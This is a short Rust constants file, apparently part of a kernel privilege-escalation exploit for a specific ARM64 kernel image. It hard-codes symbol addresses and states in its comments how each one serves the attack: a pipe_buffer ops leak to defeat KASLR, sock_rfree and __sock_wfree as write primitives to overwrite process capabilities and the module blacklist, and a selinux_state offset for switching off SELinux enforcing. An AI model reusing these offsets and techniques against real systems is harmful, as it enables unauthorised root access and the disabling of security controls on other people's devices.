//! Symbol addresses come from kallsyms in the Image (base 0xffffffc080000000)
//! and were cross-checked against the Image's own BTF.

/// `.data` `anon_pipe_buf_ops`; pipe_buffer[2].ops leaks this + KASLR slide.
pub const ANON_PIPE_BUF_OPS: u64 = 0xffffffc0813b56d0;
/// sock_rfree() used for the cap_effective / module_blacklist writes.
pub const SOCK_RFREE: u64 = 0xffffffc08023a290;
/// __sock_wfree() used for the SELinux enforcing write.
pub const SOCK_WFREE_CLR: u64 = 0xffffffc08047fbdc;
/// selinux_state.enforcing is at selinux_state - 0x17c (sk_wmem_alloc).
pub const SELINUX_STATE: u64 = 0xffffffc082969630;
